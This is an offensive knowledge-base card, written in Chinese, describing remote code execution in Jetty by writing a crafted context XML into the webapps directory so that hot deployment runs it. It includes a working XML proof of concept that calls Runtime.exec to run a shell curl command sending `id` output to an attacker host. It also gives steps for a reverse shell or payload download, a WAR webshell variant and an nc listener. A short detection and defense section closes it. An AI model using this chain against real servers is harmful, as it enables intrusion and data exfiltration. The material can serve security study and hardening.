---
id: web-java-component-jetty-webapps-xml-hotdeploy-runtime-exec-rce
title: Jetty webapps 热部署 XML 直接 RCE：<Call class=java.lang.Runtime> 实例化调用链，无需 BCEL/JSP 模块
type: scenario
domain: web
path: web/java/component
technique: jetty-webapps-xml-hotdeploy-runtime-exec-rce
aliases:
- Jetty XML 配置 RCE
- Jetty 上传 XML getshell
- Jetty XmlConfiguration 任意方法调用
- Jetty webapps 热部署
- jetty 上传 war/jsp 变体
tags:
- java
- jetty
- xml
- hotdeploy
- rce
- file-upload
- xmlconfiguration
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T04:52:23+08:00'
  notes: 已对照原文与33图核对：ContextHandler XML 中 <Call class=java.lang.Runtime name=getRuntime> 链、上传 webapps 后热部署无需重启，nc 收到 curl -F "r=uid=197108(Administrator) gid=197121 groups=197121" 回调 uid=0(root)（图26），与卡一致；JSP/WAR 变体说明与图19/25 相符。未验证点：未在本机复现 XML 热部署；不同 Jetty 大版本扫描目录/DTD 差异未逐一验证。
---

## 一句话结论

Jetty 会把 `$JETTY_BASE/webapps` 下新增的 XML 配置当作 Jetty XML 部署文件解析，而 Jetty XML 支持 `<Configure class="...">`、`<Call class="..." name="...">`、`<Arg>/<Array>` 等语法实例化任意类并调用任意方法；只要能向 `webapps` 目录写入一个 XML（任意文件上传/写入漏洞、上传功能等），放入调用 `java.lang.Runtime.getRuntime().exec("/bin/sh","-c","curl ...")` 的配置，Jetty 热部署时会直接执行命令。

## 原理

- **Jetty 的部署扫描**：Jetty 启动/运行时会扫描 `$JETTY_BASE/webapps` 下的 Web 应用与 context XML 配置；新增 WAR 或 XML 会被热部署，无需重启。context XML 由 `org.eclipse.jetty.xml.XmlConfiguration` 解析。
- **Jetty XML 是对象配置语言**：`<Configure class="...">` 按 class 实例化对象；`<Call class="java.lang.Runtime" name="getRuntime">` 在指定类上调用静态方法 `getRuntime()`；嵌套 `<Call name="exec"><Arg><Array type="String"><Item>...</Item></Array></Arg></Call>` 继续在返回对象上调用 `exec`，参数由数组构造。整个过程在解析配置时完成，等价于执行任意 Java 代码。
- **为什么选 Runtime.exec 而不是 BCEL**：这条链不依赖 `com.sun.org.apache.bcel.internal.util.ClassLoader`（JDK 8u251 之后被移除），也不依赖 JSP 模块，任何 JDK 上只要 XML 被解析就能执行；相比之下库里已有的 Jetty XML+BCEL 内存马卡受 JDK < 8u251 限制。
- **写入前提**：XML 必须出现在 `webapps` 目录（或 Jetty 配置的其它扫描目录）。常见入口是任意文件上传、后台文件管理、Zip Slip、日志写入等；原文演示把 XML 放进 webapps 后热部署成功，服务端执行 `curl -F "r=`id`" http://attacker/`，回调显示 `uid=0(root)`。
- **变体关系**：把 JSP 写入 `$JETTY_BASE/webapps/root` 或上传含 `index.jsp` 的 WAR 到 `webapps/` 也能 RCE，但前者要求 JSP 模块开启且写目录正确，后者依赖 WAR 热部署；XML 配置是最直接、对 JDK 版本无额外要求的落地方式。

## 触发条件

- 目标使用 Jetty（9/10/11 均可，行为依据 Jetty XML 配置能力），且部署扫描开启（默认启用）。
- 攻击者能向 `$JETTY_BASE/webapps`（或其它 Jetty 扫描目录）写入文件；单纯在任意目录上传文件不构成 RCE。
- 写入的文件以 `.xml` 结尾或符合 Jetty context 配置识别规则。
- Jetty 进程有执行命令的权限；XML 中引用的 `java.lang.Runtime` 未被安全策略限制。

## 利用步骤

1. 通过上传/写入漏洞把 XML 配置写入 `webapps/evil.xml`（若只能控制内容不能控制目录，先找路径穿越或压缩包解压到 webapps 的入口）。
2. XML 加载时调用 `Runtime.getRuntime().exec(new String[]{"/bin/sh","-c","curl -F \"r=`id`\" http://attacker/"})` 验证命令执行。
3. 观察回调/响应确认执行成功；把命令换成反弹 shell、写内存马或下载后续载荷。
4. 清理 XML 文件；Jetty 热部署的上下文会保留在内存中，必要时重启或移除。

## PoC

```xml
<?xml version="1.0"?>
<!DOCTYPE Configure PUBLIC "-//Jetty//Configure//EN" "https://www.eclipse.org/jetty/configure_10_0.dtd">
<Configure class="org.eclipse.jetty.server.handler.ContextHandler">
  <Call class="java.lang.Runtime" name="getRuntime">
    <Call name="exec">
      <Arg>
        <Array type="String">
          <Item>/bin/sh</Item>
          <Item>-c</Item>
          <Item>curl -F "r=`id`" http://192.168.0.0:80</Item>
        </Array>
      </Arg>
    </Call>
  </Call>
</Configure>
```

写入 `webapps/evil.xml` 后等待 Jetty 热部署，攻击机 `nc -lvnp 80` 收到 `r=uid=0(root) gid=0(root) ...`。原文截图确认回调成功。

WAR 变体：

```bash
zip -r shell.war index.jsp    # index.jsp 为 JSP WebShell
# 上传 shell.war 到 $JETTY_BASE/webapps/，Jetty 解包部署
```

## 变体与关联

- 变体：JSP 直接写入 `$JETTY_BASE/webapps/root`（JSP 模块开启且路径可写时），或写入 work 临时目录（原文测试该目录下没有可访问的 webapps，未成功，不建议依赖）。
- 变体：XML 中改成 `<New class="...">` 实例化任意类、调用 setter 或构造方法，可用于部署内存马/Filter（见关联卡）。
- 关联：[[web-java-component-jetty-xml-bcel-filter-memshell]]（同一 XML 热部署入口，但用 BCEL ClassLoader 加载 Filter 内存马，受 JDK < 8u251 限制；本卡用 Runtime.exec 直接命令执行，无 BCEL/JSP 依赖）、[[web-java-component-jetty9-servlethandler-servlet-memshell]]、[[web-java-component-jetty9-servlethandler-filter-memshell]]（已在 JVM 内执行时的注册面）。
- 边界：Jetty 10/11 使用 jakarta 体系但 XML 配置语法相同；若部署扫描被关闭或 `webapps` 只读，本链不成立；XML 中的 `Runtime` 调用可能被 RASP/安全管理器拦截。

## 检测与防御

- 检测：监控 `webapps` 目录新增/修改的 `.xml`、`.war`、`.jsp` 文件；告警含 `<Configure`、`<Call class="java.lang.Runtime"`、`getRuntime`、`exec`、`$$BCEL$$`、`<New class=` 的 XML 内容。
- 检测：Jetty 热部署日志出现未知 context；服务进程在部署后立即创建子进程（curl、sh、nc）或产生出网连接。
- 防御：不要允许不可信用户向 `webapps` 写入文件；生产环境关闭不需要的 XML context 部署/热部署，把 `webapps` 设为只读；及时修复上游任意文件上传/写入漏洞。
- 防御：以最小权限运行 Jetty，限制进程可执行命令与出网；对 XML 配置做内容白名单（Jetty 支持配置类白名单时按版本文档启用）。
